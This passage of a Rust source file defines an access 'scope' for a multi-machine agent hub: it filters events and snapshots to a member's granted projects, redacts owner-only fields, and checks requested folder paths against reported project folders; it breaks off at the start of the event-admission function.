//! What one member or viewer may see and do (ADR-0049): the projects they were granted. A `Scope` follows the event stream a client
//! receives, remembers which project each agent, worktree, terminal and approval belongs to, and so can say for every event and every
//! command whether it is theirs. It is pure (no I/O) so the rules are tested on plain event sequences.
//!
//! Unattributed terminals and whole-machine commands are outside project scope. Shared board events and snapshots stay hidden from
//! scoped windows. `TaskRead` and `TaskReviewRead` check for a grant on the board's project before reading. The owner has no scope.
//!
//! A member may also browse, choose and start in folders of a granted project on its machine (ADR-0049 Amendment A, #1049). The hub
//! cannot look at another machine's disk, so a folder is placed by its spelling against the folders the machines reported for each
//! project ([`Scope::command_allowed`]), and the folder the machine then really opened, links followed, is checked again in its answer
//! ([`Scope::confine_answer`]); a start needs no second look, since the machine starts only in the exact real folder it was asked for.

use std::collections::{BTreeMap, BTreeSet};
use std::sync::Arc;

use agora_protocol::v1::command_request::Command as C;
use agora_protocol::v1::event::Body;
use agora_protocol::v1::{self, Event};

use crate::project_names::workspace_root;
use crate::projection::{qualified, split_key, View};

/// ADR-0069: what anyone but the owner is shown of a machine's own executable (`NodeOnline.binary`): its file name only. No folder is
/// kept, not even the one it is in: a program kept straight in its user's home (`/home/alice/agora`, `C:\Users\alice\agora.exe`)
/// would show the user name there (#598 cross-review), and the hub cannot tell which folder is a home on another machine.
pub fn short_binary(path: &str) -> String {
    path.split(['/', '\\'])
        .rfind(|p| !p.is_empty())
        .unwrap_or_default()
        .to_string()
}

/// Redacts node startup facts before sending them to a window. ADR-0124 evidence is hub-only.
pub fn redact_startup(ev: &Event, owner: bool) -> Option<Event> {
    let Some(Body::NodeOnline(start)) = &ev.body else {
        return None;
    };
    if start.retained_agent_runs.is_empty()
        && start.process_run_id.is_empty()
        && (owner || start.binary.is_empty())
    {
        return None;
    }
    let mut shown = ev.clone();
    if let Some(Body::NodeOnline(start)) = &mut shown.body {
        start.retained_agent_runs.clear();
        // ADR-0039 Amendment D: the run ID is the hub's evidence only.
        start.process_run_id.clear();
        if !owner {
            start.binary = short_binary(&start.binary);
        }
    }
    Some(shown)
}

/// ADR-0134 decision 4 (M3.10): `AgentStarted.account_id` is shown to the owner's full window only; everyone else (members, viewers,
/// scoped windows) gets it empty. ADR-0155 (t-2980): so is `AgentStarted.first_run_id`, the identity a team names, as the owner's
/// snapshot shows it (`AgentSnapshot.first_run_id`, 61): without it that window could not choose an agent started, or give a role to
/// a run resumed, after its snapshot. ADR-0170 (t-5916): so is `AgentStarted.parent_run_id`, the run that asked, which is that
/// agent's ledger identity when it asked in its first run. ADR-0155 slice 2 supplement (t-2128, agora-ac F2): so is the grant a team change carries
/// (`TeamChanged.grant`: its signature, nonce and signer device id are the owner's alone). ADR-0157 Amendment A (agora-ac F1): so are
/// the folders a machine could not open (`NodeOnline.missing_projects`), as the snapshot holds them for the owner's full window only:
/// they can name the machine's user and projects outside a scoped window's grant, and have no short form; the owner's full window
/// gets them within [`agora_protocol::missing_projects_kept`]'s caps. ADR-0169 (t-6005): so are a flow's statement and actor
/// (`FlowChanged`). ADR-0041 Amendment C (t-3922): so is the reason a machine gives for
/// gating typing (`NodeTyping.reason`, a code about the owner's policy file); the owner's full window gets it only as the hub keeps it
/// ([`crate::projection::typing_reason_kept`]). ADR-0151 Amendment A: so is the root step left on a machine (`NodeOnline.root_step_build`
/// and `root_step_command`): the command names the machine's folders; the owner's full window gets it only as
/// [`agora_protocol::root_step_kept`] keeps it. ADR-0151 (t-10724): so is the fix for a machine's agent namespaces
/// (`NodeOnline.agent_namespaces_fix`, it names the machine's folders); every window gets the code, all only as
/// [`agora_protocol::agent_namespaces_kept`] keeps them. What confinement closes there (t-10728, ADR-0083 Amendment B) goes to every
/// window, in the words [`agora_protocol::machine_confinement_kept`] keeps. `None` when nothing needs to change.
pub fn redact_account(ev: &Event, owner_window: bool) -> Option<Event> {
    match &ev.body {
        // The owner's full window gets the list and the root step within their caps, as the snapshot keeps them; every other window
        // gets neither.
        Some(Body::NodeOnline(start)) => {
            let missing = if owner_window {
                agora_protocol::missing_projects_kept(&start.missing_projects)
            } else {
                Vec::new()
            };
            let (build, command) = owner_window
                .then(|| {
                    agora_protocol::root_step_kept(&start.root_step_build, &start.root_step_command)
                })
                .flatten()
                .unwrap_or_default();
            // ADR-0151 (t-10724): the code to every window, as kept; its fix to the owner's full window only.
            let (namespaces, mut fix) = agora_protocol::agent_namespaces_kept(
                &start.agent_namespaces,
                &start.agent_namespaces_fix,
            );
            if !owner_window {
                fix.clear();
            }
            let (sockets, offline) = agora_protocol::machine_confinement_kept(
                &start.confinement_sockets,
                &start.confinement_offline,
            );
            if missing == start.missing_projects
                && build == start.root_step_build
                && command == start.root_step_command
                && namespaces == start.agent_namespaces
                && fix == start.agent_namespaces_fix
                && sockets == start.confinement_sockets
                && offline == start.confinement_offline
            {
                return None;
            }
            let mut shown = ev.clone();
            if let Some(Body::NodeOnline(start)) = &mut shown.body {
                start.missing_projects = missing;
                start.root_step_build = build;
                start.root_step_command = command;
                start.agent_namespaces = namespaces;
                start.agent_namespaces_fix = fix;
                start.confinement_sockets = sockets;
                start.confinement_offline = offline;
            }
            Some(shown)
        }
        // ADR-0169 (t-6005): so are a flow's statement (the owner's signature, nonce and device) and who changed it, as the snapshot's
        // flows hold them for the owner's full window only.
        Some(Body::FlowChanged(c))
            if !owner_window
                && (c.statement.is_some()
                    || !c.specialist_pins.is_empty()
                    || !c.actor_person_id.is_empty()
                    || !c.actor_device_id.is_empty()) =>
        {
            let mut shown = ev.clone();
            if let Some(Body::FlowChanged(c)) = &mut shown.body {
                crate::projection::cut_flow(c);
            }
            Some(shown)
        }
        // t-3205 S11b: so is the person who set the grant (`actor_person_id` on the hub's statement that carried it).
        Some(Body::TeamChanged(c))
            if !owner_window && (c.grant.is_some() || !c.actor_person_id.is_empty()) =>
        {
            let mut shown = ev.clone();
            if let Some(Body::TeamChanged(c)) = &mut shown.body {
                c.grant = None;
                c.actor_person_id.clear();
            }
            Some(shown)
        }
        // ADR-0041 Amendment C (t-3922): a typing report's reason is the owner's full window's only, and even there only as the hub
        // keeps it (a row a hub of the schema step stored was not cleaned).
        Some(Body::NodeTyping(t))
            if !t.reason.is_empty()
                && (!owner_window || !crate::projection::typing_reason_kept(t)) =>
        {
            let mut shown = ev.clone();
            if let Some(Body::NodeTyping(t)) = &mut shown.body {
                t.reason.clear();
            }
            Some(shown)
        }
        Some(Body::AgentStarted(s))
            if !owner_window
                && (!s.first_run_id.is_empty()
                    || !s.account_id.is_empty()
                    || !s.parent_run_id.is_empty()) =>
        {
            let mut shown = ev.clone();
            if let Some(Body::AgentStarted(s)) = &mut shown.body {
                s.first_run_id.clear();
                s.account_id.clear();
                s.parent_run_id.clear();
            }
            Some(shown)
        }
        _ => None,
    }
}

/// A project's hub-wide key on a machine (`node/project`), its id folded (ADR-0115): an older node's spelling of a repository on a
/// case-insensitive host, in an event, a command or a grant made before, is the same project as the folded one the view holds.
fn pq(node: &str, project: &str) -> String {
    qualified(node, &agora_core::fold_project_id(project))
}

#[derive(Debug, Clone, Default)]
pub struct Scope {
    /// Granted projects, `node/project`.
    projects: BTreeSet<String>,
    /// Hub-wide key of a checkout, worktree, agent, terminal or approval → the `node/project` it belongs to.
    checkouts: BTreeMap<String, String>,
    worktrees: BTreeMap<String, String>,
    workspaces: BTreeMap<String, String>,
    agents: BTreeMap<String, String>,
    terminals: BTreeMap<String, String>,
    approvals: BTreeMap<String, String>,
    /// ADR-0210: the open pauses of one project, for who may change one.
    pauses: BTreeMap<String, String>,
    /// ADR-0210: the open pauses this window was sent something of. It hears how each goes on and ends, also when no row is left that it
    /// may see.
    shown_pauses: BTreeSet<String>,
    /// The folder each checkout (`checkout:<key>`) and workspace (`workspace:<key>`) was reported in, with its machine and project.
    folders: BTreeMap<String, Folder>,
    /// ADR-0049 Amendment B addendum (t-945): the window asked for the shared boards of its projects (`Subscribe.scoped_shared_boards`):
    /// they are in its cut and its stream, projected ([`Self::cut_shared_boards`], [`Self::project_board_event`]).
    shared_boards: bool,
    /// ADR-0130: this window is signed in as a member and can receive hints for its shared boards.
    member_notice_hints: bool,
}

/// ADR-0049 Amendment B addendum: the project of a shared-board event a scoped window that opted in may get, projected; `None` for
/// every other body. Only these are ever projected; any other board body stays out of such a window.
fn board_project(body: &Body) -> Option<&str> {
    match body {
        Body::TaskChanged(e) => Some(&e.project_id),
        Body::TaskReviewChanged(e) => Some(&e.project_id),
        Body::TaskReviewEnabled(e) => Some(&e.project_id),
        Body::TaskReviewDisabled(e) => Some(&e.project_id),
        Body::TaskParentLinked(e) => Some(&e.project_id),
        Body::TaskAnchorChanged(e) => Some(&e.project_id),
        Body::TaskFieldsChanged(e) => Some(&e.project_id),
        _ => None,
    }
}

/// A project's folder on one machine, as that machine reported it (ADR-0049 Amendment A).
#[derive(Debug, Clone)]
struct Folder {
    node: String,
    path: String,
    /// `node/project`.
    project: String,
}

/// The parts of an absolute folder path, spelled as `unix` or Windows paths are: split on `/` alone on Unix (where `\` is an
/// ordinary character of a name), on `/` and `\` on Windows, empty parts dropped (`/a//b/` is `/a/b`). `None` for a relative path or
/// one with a `.` or `..` part, so a path names a folder only by going down from the root; on Windows also for a part that ends in a
/// dot or a space (which Windows drops, so `mine.` would be `mine`) and for a `:` anywhere but a drive (an alternate data stream).
/// ADR-0171 (t-5890 step 3): a folder name that is one plain part on any machine: no separator, no NUL, not `.` or `..`. The machine
/// applies its own, stricter rule (`clones::folder_name_refusal`).
fn plain_name(name: &str) -> bool {
    !matches!(name, "." | "..") && !name.contains(['/', '\\', '\0'])
}

fn path_parts(path: &str, unix: bool) -> Option<Vec<&str>> {
    if path.contains('\0') {
        return None;
    }
    let b = path.as_bytes();
    let absolute = if unix {
        path.starts_with('/')
    } else {
        path.starts_with(r"\\")
            || path.starts_with("//")
            || (b.len() >= 3
                && b[0].is_ascii_alphabetic()
                && b[1] == b':'
                && (b[2] == b'\\' || b[2] == b'/'))
    };
    if !absolute {
        return None;
    }
    let parts: Vec<&str> = if unix {
        path.split('/').filter(|p| !p.is_empty()).collect()
    } else {
        path.split(['/', '\\']).filter(|p| !p.is_empty()).collect()
    };
    // `C:` first, or second after `\\?\`.
    let drive = |i: usize, p: &str| {
        i <= 1 && p.len() == 2 && p.as_bytes()[0].is_ascii_alphabetic() && p.ends_with(':')
    };
    let fine = |(i, p): (usize, &&str)| {
        !matches!(*p, "." | "..")
            && (unix || drive(i, p) || !(p.ends_with(['.', ' ']) || p.contains(':')))
    };
    parts.iter().enumerate().all(fine).then_some(parts)
}

/// Whether two path parts name the same entry on a case-insensitive file system (NTFS, APFS): compared letter by letter after a simple
/// lower-casing, so `É` and `é` are one name. Not a full fold: `ß` stays `ß` (NTFS does not make it `SS`), which is what those systems do.
fn same_name_ignoring_case(a: &str, b: &str) -> bool {
    a.chars()
        .flat_map(char::to_lowercase)
        .eq(b.chars().flat_map(char::to_lowercase))
}

impl Scope {
    /// The scope of `projects` over what the hub already knows.
    pub fn from_view(projects: BTreeSet<String>, view: &View) -> Self {
        // ADR-0115: a grant given in an older spelling is the folded project's.
        let projects = projects
            .into_iter()
            .map(|p| match split_key(&p) {
                Some((node, project)) => pq(node, project),
                None => p,
            })
            .collect();
        let mut s = Self {
            projects,
            ..Self::default()
        };
        // The machine is the one that reported it (the key's producer), never the node id inside the event.
        for (k, (_, project, path)) in &view.checkouts {
            if let Some((node, _)) = split_key(k) {
                s.checkouts.insert(k.clone(), pq(node, project));
                s.add_folder(format!("checkout:{k}"), node, project, path);
            }
        }
        for (k, w) in &view.worktrees {
            if let Some(p) = s.checkouts.get(&w.checkout_id).cloned() {
                s.worktrees.insert(k.clone(), p);
            }
        }
        for (k, w) in &view.workspaces {
            s.workspaces
                .insert(k.clone(), pq(&w.node_id, &w.project_id));
            s.add_folder(
                format!("workspace:{k}"),
                &w.node_id,
                &w.project_id,
                workspace_root(w),
            );
        }
        for (k, a) in &view.agents {
            if let Some((node, _)) = split_key(k) {
                s.agents.insert(k.clone(), pq(node, &a.project_id));
            }
        }
        for (k, t) in &view.terminals {
            if let Some(p) = s.agents.get(&t.agent_id).cloned() {
                s.terminals.insert(k.clone(), p);
            }
        }
        for (k, a) in &view.approvals {
            if let Some(p) = s.agents.get(&a.agent_id).cloned() {
                s.approvals.insert(k.clone(), p);
            }
        }
        for (node, n) in &view.nodes {
            for p in &n.pauses {
                s.note_pause(node, p);
                if s.cut_pause(node, p).is_some() {
                    s.shown_pauses.insert(qualified(node, &p.pause_id));
                }
            }
        }
        s
    }

    /// ADR-0210: whose a pause is. One of the whole machine is nobody's here.
    fn note_pause(&mut self, node: &str, p: &v1::AgentsPauseChanged) {
        let key = qualified(node, &p.pause_id);
        if p.project_id.is_empty() {
            self.pauses.remove(&key);
        } else {
            self.pauses.insert(key, pq(node, &p.project_id));
        }
    }

    /// ADR-0210: `node` starts its announcement, or is gone: what it said of pauses before no longer counts, as in the view.
    fn forget_pauses(&mut self, node: &str) {
        let of_node = |key: &String| split_key(key).is_some_and(|(n, _)| n == node);
        self.pauses.retain(|key, _| !of_node(key));
        self.shown_pauses.retain(|key| !of_node(key));
    }

    /// ADR-0210: `p` as this window may see it: only its rows of agents the person sees, the project only when it is theirs, and nobody's
    /// name. `None`: nothing of it is theirs.
    fn cut_pause(&self, node: &str, p: &v1::AgentsPauseChanged) -> Option<v1::AgentsPauseChanged> {
        let project = !p.project_id.is_empty() && self.projects.contains(&pq(node, &p.project_id));
        let mut shown = p.clone();
        shown.rows.retain(|r| self.agent_visible(node, &r.agent_id));
        if !project && shown.rows.is_empty() {
            return None;
        }
        if !project {
            shown.project_id.clear();
        }
        shown.person_id.clear();
        shown.person_name.clear();
        Some(shown)
    }

    /// ADR-0210: the event of a pause that [`Self::admit`] let through, cut to this window.
    pub(crate) fn cut_pause_event(&self, ev: &Event) -> Option<Event> {
        let Some(Body::AgentsPauseChanged(p)) = &ev.body else {
            return None;
        };
        let shown = self
            .cut_pause(&ev.producer_id, p)
            .unwrap_or_else(|| v1::AgentsPauseChanged {
                project_id: String::new(),
                person_id: String::new(),
                person_name: String::new(),
                rows: Vec::new(),
                ..p.clone()
            });
        Some(Event {
            body: Some(Body::AgentsPauseChanged(shown)),
            ..ev.clone()
        })
    }

    /// ADR-0049 Amendment B addendum (t-945): this window asked for the shared boards of the projects it holds on any machine
    /// (`Subscribe.scoped_shared_boards`). It gives no command permission.
    pub fn with_shared_boards(mut self) -> Self {
        self.shared_boards = true;
        self
    }

    pub(crate) fn with_member_notice_hints(mut self) -> Self {
        self.member_notice_hints = true;
        self
    }

    /// Whether `agent` (a hub-wide `<node>/<agent>` key) runs where the person holds `project`; an empty id is no agent.
    fn board_agent_visible(&self, agent: &str, project: &str) -> bool {
        !agent.is_empty() && self.shared_agent_visible(agent, project)
    }

    /// ADR-0049 Amendment B point 2: a task's owner, its anchor (the agent and its context), the agent that gave it back (with its
    /// reason) and a report's reporter, each left out when that agent runs where the person does not hold the project, independently of
    /// one another. A hidden owner marks the task held (`owner_hidden`). Pickup facts are the owner's (ADR-0131).
    fn redact_task(&self, task: &mut crate::projection::TaskView) {
        let project = task.project_id.clone();
        if !task.owner.is_empty() && !self.board_agent_visible(&task.owner, &project) {
            task.owner.clear();
            task.owner_hidden = true;
        }
        if task
            .anchor
            .as_ref()
            .is_some_and(|a| !self.board_agent_visible(&a.agent_id, &project))
        {
            task.anchor = None;
        }
        if let Some(fields) = &mut task.fields {
            self.redact_fields(fields, &project);
        }
        task.pickup_eligible = false;
        task.picked_up = None;
        // ADR-0156 slice 3 (t-3205 S8): the holder's checkpoint stays the owner's, as its event does (agora-ac's redaction rule, at its
        // strictest: a scoped window never gets the holder's words or its id through it).
        task.checkpoint = None;
        // ADR-0156 slice 3 (t-3704): the last hand-on names the holders and stays the owner's too, as its history line does.
        task.last_transfer = None;
    }

    /// The give-back's agent and its reason, when that agent is out of sight. `created_by` is a person (the hub's user id), kept.
    fn redact_fields(&self, fields: &mut v1::TaskFields, project: &str) {
        if !fields.released_by.is_empty() && !self.board_agent_visible(&fields.released_by, project)
        {
            fields.released_by.clear();
            fields.release_reason.clear();
        }
    }

    /// A report's reporter, when out of sight (its report stays behind `TaskReviewRead`'s own rule). The reviewer is a person, kept.
    fn redact_review(&self, review: &mut v1::TaskReview, project: &str) {
        if !self.board_agent_visible(&review.reporting_agent_id, project) {
            review.reporting_agent_id.clear();
            // The person's words go with the report's text, which `task_review_read` keeps from this window then (ADR-0125 Amendment E).
            review.return_note.clear();
        }
    }

    /// ADR-0049 Amendment B addendum: the shared boards of a window that opted in: every hub-board task (never a legacy row) of a
    /// project the person holds on some machine, each redacted ([`Self::redact_task`]), with its review metadata and the projects
    /// whose review is on.
    fn cut_shared_boards(&self, view: &View, out: &mut View) {
        for (key, task) in &view.tasks {
            if task.legacy_writer.is_some() || !self.has_shared_project(&task.project_id) {
                continue;
            }
            let mut task = (**task).clone();
            self.redact_task(&mut task);
            if let Some(review) = view.task_reviews.get(key) {
                let mut review = review.clone();
                self.redact_review(&mut review, &task.project_id);
                out.task_reviews.insert(key.clone(), review);
            }
            out.tasks.insert(key.clone(), Arc::new(task));
        }
        out.review_projects = view
            .review_projects
            .iter()
            .filter(|p| self.has_shared_project(p))
            .cloned()
            .collect();
    }

    /// Whether a window that opted in gets this shared-board event: written by the hub, of a project the person holds somewhere.
    fn board_admitted(&self, producer: &str, body: &Body) -> bool {
        self.shared_boards
            && producer == crate::ca::RESERVED_HUB_ID
            && board_project(body).is_some_and(|p| self.has_shared_project(p))
    }

    /// ADR-0049 Amendment B addendum: a shared-board event as a window that opted in gets it ([`Self::admit`] let it through):
    /// redacted as the snapshot's rows are, the owner's absence said with `owner_redacted`. `None` for a body it does not project:
    /// such an event is dropped for this window, never passed as it is.
    pub fn project_board_event(&self, ev: &Event) -> Option<Event> {
        let mut ev = ev.clone();
        match ev.body.as_mut()? {
            Body::TaskChanged(e) => {
                if !e.claimed_by_agent_id.is_empty()
                    && !self.board_agent_visible(&e.claimed_by_agent_id, &e.project_id)
                {
                    e.claimed_by_agent_id.clear();
                    e.owner_redacted = true;
                }
            }
            Body::TaskAnchorChanged(e) => {
                if e.anchor
                    .as_ref()
                    .is_some_and(|a| !self.board_agent_visible(&a.agent_id, &e.project_id))
                {
                    e.anchor = None;
                }
            }
            Body::TaskFieldsChanged(e) => {
                let project = e.project_id.clone();
                if let Some(fields) = &mut e.fields {
                    self.redact_fields(fields, &project);
                }
            }
            Body::TaskReviewChanged(e) => {
                let project = e.project_id.clone();
                if let Some(review) = &mut e.review {
                    self.redact_review(review, &project);
                }
            }
            Body::TaskReviewEnabled(_)
            | Body::TaskReviewDisabled(_)
            | Body::TaskParentLinked(_) => {}
            _ => return None,
        }
        Some(ev)
    }

    /// Whether `ev` is a shared-board event a window that opted in gets only through [`Self::project_board_event`].
    pub fn is_board_event(ev: &Event) -> bool {
        ev.body.as_ref().is_some_and(|b| board_project(b).is_some())
    }

    fn team_member_visible(&self, node: &str, agent: &str, project: &str) -> bool {
        let project = pq(node, project);
        // Like a board claimer, an assigned member can exist before its agent is announced.
        self.projects.contains(&project)
            && self
                .agents
                .get(&qualified(node, agent))
                .is_none_or(|known| known == &project)
    }

    /// Team versions still advance when a change has no visible members (ADR-0155).
    pub(crate) fn redact_team_roster(&self, ev: &Event) -> Option<Event> {
        let Some(Body::TeamChanged(team)) = &ev.body else {
            return None;
        };
        let visible = |agent: &v1::TeamAgentIdentity| {
            self.team_member_visible(&agent.node_id, &agent.agent_id, &team.project_id)
        };
        let member_visible = |member: &v1::TeamMember| member.agent.as_ref().is_some_and(visible);
        if team.upserted.iter().all(member_visible) && team.removed.iter().all(visible) {
            return None;
        }
        let mut shown = ev.clone();
        if let Some(Body::TeamChanged(team)) = &mut shown.body {
            team.upserted.retain(member_visible);
            team.removed.retain(visible);
        }
        Some(shown)
    }

    /// An admitted helper does not grant visibility into the agent that started it (ADR-0049).
    pub(crate) fn redact_helper_parent(&self, ev: &Event) -> Option<Event> {
        let (local, remote_node, remote_agent) = match ev.body.as_ref()? {
            Body::AgentStarted(start) => (
                &start.parent_agent_id,
                &start.parent_node_id,
                &start.parent_node_agent_id,
            ),
            Body::AgentInterrupted(interrupted) => (
                &interrupted.parent_agent_id,
                &interrupted.parent_node_id,
                &interrupted.parent_node_agent_id,
            ),
            _ => return None,
        };
        let hide_local = !local.is_empty() && !self.agent_visible(&ev.producer_id, local);
        let hide_remote = self.hide_remote_parent(remote_node, remote_agent);
        if !hide_local && !hide_remote {
            return None;
        }

        let mut shown = ev.clone();
        match shown.body.as_mut()? {
            Body::AgentStarted(start) => {
                if hide_local {
                    start.parent_agent_id.clear();
                }
                if hide_remote {
                    start.parent_node_id.clear();
                    start.parent_node_agent_id.clear();
                    start.grant_id.clear();
                }
            }
            Body::AgentInterrupted(interrupted) => {
                if hide_local {
                    interrupted.parent_agent_id.clear();
                }
                if hide_remote {
                    interrupted.parent_node_id.clear();
                    interrupted.parent_node_agent_id.clear();
                }
            }
            _ => return None,
        }
        Some(shown)
    }

    fn hide_remote_parent(&self, node: &str, agent: &str) -> bool {
        (!node.is_empty() || !agent.is_empty())
            && (node.is_empty() || agent.is_empty() || !self.agent_visible(node, agent))
    }

    /// Remembers (or, for a known key, replaces) where a checkout or workspace is.
    fn add_folder(&mut self, key: String, node: &str, project: &str, path: &str) {
        self.folders.insert(
            key,
            Folder {
                node: node.into(),
                path: path.into(),
                project: pq(node, project),
            },
        );
    }

    /// The project `path` on `node` belongs to by the folders the machine reported: the project of the nearest reported folder that is
    /// `path` or holds it, as the machine itself places a folder for a device limited to some projects (`known_project`). `None` when
    /// no reported folder holds it, when two projects were reported in that nearest folder, or when the path is no plain absolute path
    /// in that machine's spelling ([`path_parts`]).
    fn project_of_folder(&self, node: &str, path: &str) -> Option<&str> {
        let holding: Vec<(usize, &str)> = self
            .folders
            .values()
            .filter(|f| f.node == node)
            .filter_map(|f| {
                let unix = f.path.starts_with('/') && !f.path.starts_with("//");
                let root = path_parts(&f.path, unix)?;
                let at = path_parts(path, unix)?;
                let holds = !root.is_empty()
                    && at.len() >= root.len()
                    && at[..root.len()].iter().zip(root.iter()).all(|(a, b)| {
                        if unix {
                            a == b
                        } else {
                            same_name_ignoring_case(a, b)
                        }
                    });
                holds.then_some((root.len(), f.project.as_str()))
            })
            .collect();
        let nearest = holding.iter().map(|(depth, _)| *depth).max()?;
        let mut projects = holding
            .into_iter()
            .filter(|(depth, _)| *depth == nearest)
            .map(|(_, p)| p);
        let project = projects.next()?;
        projects.all(|other| other == project).then_some(project)
    }

    /// The granted project (`node/project`) that holds the folder `path` on `node`, if one does.
    fn granted_folder(&self, node: &str, path: &str) -> Option<&str> {
        self.project_of_folder(node, path)
            .filter(|p| self.projects.contains(*p))
    }

    /// ADR-0100 Amendment C: the project an ended agent belongs to now, by the id of the terminal it had (`t-<agent id>`), so that who may
    /// watch it live may read what its machine still keeps of it. Read at each subscription from the agents this window holds, never
    /// remembered from the end; only for a subscription, never for keys or a size. A terminal sign-in's id names no agent.
    fn agent_of_closed_terminal(&self, node: &str, terminal: &str) -> Option<&String> {
        self.agents
            .get(&qualified(node, terminal.strip_prefix("t-")?))
    }

    fn granted(&self, project: Option<&String>) -> bool {
        project.is_some_and(|p| self.projects.contains(p))
    }

    /// ADR-0173 / ADR-0176: whether this window sees the held work of the folder with hub-wide id `workspace`: the one rule for the
    /// live `WorkspaceHeldChanged` and the snapshot's `workspace_held`, as the workspace's other events (the owner and the project's
    /// members; its paths are the folder's names).
    fn held_seen(&self, workspace: &str) -> bool {
        self.granted(self.workspaces.get(workspace))
    }

    /// Does the machine host any granted project? Only then does the person see it.
    fn node_visible(&self, node: &str) -> bool {
        let prefix = format!("{node}/");
        self.projects.iter().any(|p| p.starts_with(&prefix))
    }

    /// The view this person gets: only what belongs to a granted project, and machines that host one.
    pub fn filter_view(&self, view: &View) -> View {
        let mut out = View::default();
        for (k, n) in &view.nodes {
            if self.node_visible(k) {
                let mut n = n.clone();
                n.jobs.retain(|j| self.agent_visible(k, &j.agent_id));
                n.pauses = n
                    .pauses
                    .iter()
                    .filter_map(|p| self.cut_pause(k, p))
                    .collect();
                n.binary = short_binary(&n.binary);
                // ADR-0157 Amendment A (agora-ac F1): the owner's full window only, never a scoped one, an owner's included.
                n.missing_projects.clear();
                // ADR-0151 Amendment A (t-6046): so is the root step, whose command names the machine's folders.
                n.root_step = None;
                // ADR-0151 (t-10724): and the fix for its agents' namespaces; the code stays.
                n.agent_namespaces.1.clear();
                // t-13685: whether it could take the hub over is the owner's full window's only.
                n.standby_ready = None;
                // ADR-0032: so is why its tunnel is down.
                n.ssh_tunnel = None;
                // ADR-0041 Amendment C (t-3922): the same for the reason a machine gives for gating typing; its mode stays.
                if let Some(t) = n.typing.as_mut() {
                    t.reason.clear();
                }
                out.nodes.insert(k.clone(), n);
            }
        }
        for (k, d) in &view.trusted_devices {
            if self.node_visible(k) {
                out.trusted_devices.insert(k.clone(), d.clone());
            }
        }
        for (k, c) in &view.checkouts {
            if self.granted(self.checkouts.get(k)) {
                out.checkouts.insert(k.clone(), c.clone());
            }
        }
        for (k, w) in &view.worktrees {
            if self.granted(self.worktrees.get(k)) {
                out.worktrees.insert(k.clone(), w.clone());
            }
        }
        // ADR-0176: a folder's held work, by the live `WorkspaceHeldChanged`'s own rule (both keyed by the hub-wide workspace id).
        for (k, held) in &view.workspace_held {
            if self.held_seen(k) {
                out.workspace_held.insert(k.clone(), held.clone());
            }
        }
        for (k, w) in &view.workspaces {
            if self.granted(self.workspaces.get(k)) {
                out.workspaces.insert(k.clone(), w.clone());
            }
        }
        for (agent, workspace) in &view.agent_workspaces {
            if self.granted(self.agents.get(agent)) && self.granted(self.workspaces.get(workspace))
            {
                out.agent_workspaces
                    .insert(agent.clone(), workspace.clone());
            }
        }
        for (k, a) in &view.agents {
            if self.granted(self.agents.get(k)) {
                let mut a = a.clone();
                // ADR-0134 decision 4 (M3.10): which of the owner's accounts an agent runs under is the owner's to see.
                a.account_id.clear();
                // ADR-0155 (field 61): so is the identity a team names (the unscoped owner sets roles).
                a.first_run = None;
                if !a.parent_agent_id.is_empty()
                    && !self.granted(self.agents.get(&a.parent_agent_id))
                {
                    a.parent_agent_id.clear();
                }
                if self.hide_remote_parent(&a.parent_node_id, &a.parent_node_agent_id) {
                    a.parent_node_id.clear();
                    a.parent_node_agent_id.clear();
                }
                out.agents.insert(k.clone(), a);
            }
        }
        for (k, t) in &view.terminals {
            if self.granted(self.terminals.get(k)) {
                out.terminals.insert(k.clone(), t.clone());
            }
        }
        for (k, a) in &view.approvals {
            if self.granted(self.approvals.get(k)) {
                out.approvals.insert(k.clone(), a.clone());
            }
        }
        for (k, l) in &view.leases {
            if self.granted(self.agents.get(&l.0)) {
                out.leases.insert(k.clone(), l.clone());
            }
        }
        std::sync::Arc::make_mut(&mut out.local_boards).extend(
            view.local_boards
                .iter()
                .filter(|((writer, project), _)| self.projects.contains(&pq(writer, project)))
                .map(|(key, board)| (key.clone(), board.clone())),
        );
        // ADR-0155 (t-2125 slice 2b-2b): so does its team; a shared board's (no writer, t-2931) where that board goes.
        std::sync::Arc::make_mut(&mut out.teams).extend(
            view.teams
                .iter()
                .filter(|((writer, project), _)| {
                    if writer.is_empty() {
                        self.shared_boards && self.has_shared_project(project)
                    } else {
                        self.projects.contains(&pq(writer, project))
                    }
                })
                .map(|(key, team)| {
                    let (_, project) = key;
                    let visible =
                        |node: &str, agent: &str| self.team_member_visible(node, agent, project);
                    // t-2128 S7a: the leader's grant stays in the owner's full window.
                    let team = if team.grant.is_none()
                        && team
                            .members
                            .keys()
                            .all(|(node, agent, _)| visible(node, agent))
                    {
                        team.clone()
                    } else {
                        let mut cut = team.as_ref().clone();
                        cut.grant = None;
                        cut.members
                            .retain(|(node, agent, _), _| visible(node, agent));
                        std::sync::Arc::new(cut)
                    };
                    (key.clone(), team)
                }),
        );
        // ADR-0169 (t-6005): so does its flow in force, without the statement and actor (the owner's full window's alone).
        let board_seen = |(writer, project): &(String, String)| {
            if writer.is_empty() {
                self.shared_boards && self.has_shared_project(project)
            } else {
                self.projects.contains(&pq(writer, project))
            }
        };
        out.flows
            .extend(
                view.flows
                    .iter()
                    .filter(|(key, _)| board_seen(key))
                    .map(|(key, flow)| {
                        let mut cut = flow.clone();
                        crate::projection::cut_flow(&mut cut);
                        (key.clone(), cut)
                    }),
            );
        // ADR-0176: and its use, by the same rule.
        out.flow_use.extend(
            view.flow_use
                .iter()
                .filter(|(key, _)| board_seen(key))
                .map(|(key, used)| (key.clone(), *used)),
        );
        // ADR-0169 Amendment D (t-11088 b3c): and its other flows in force, cut the same way.
        out.flows_beside.extend(
            view.flows_beside
                .iter()
                .filter(|(key, _)| board_seen(key))
                .map(|(key, beside)| {
                    let cut = beside
                        .iter()
                        .map(|(flow, used)| {
                            let mut cut = flow.clone();
                            crate::projection::cut_flow(&mut cut);
                            (cut, *used)
                        })
                        .collect();
                    (key.clone(), cut)
                }),
        );
        // ADR-0103: the messages a member would have got live (`admit`): placed by their sender, in a granted project. A recipient's
        // copy and the messages placed in no project stay the owner's.
        // t-3741: a person's Team chat messages as the live rule gives them (`sees_person_message`).
        out.messages = std::sync::Arc::new(view.messages.cut(
            |p| self.projects.contains(p),
            |m| self.sees_person_message(m),
        ));
        if self.shared_boards {
            self.cut_shared_boards(view, &mut out);
        }
        out
    }

    /// Takes one event of the stream in order, remembers what it teaches, and says whether this person may see it.
    pub fn admit(&mut self, ev: &Event) -> bool {
        let node = ev.producer_id.as_str();
        let q = |id: &str| qualified(node, id);
        let Some(body) = &ev.body else { return false };
        match body {
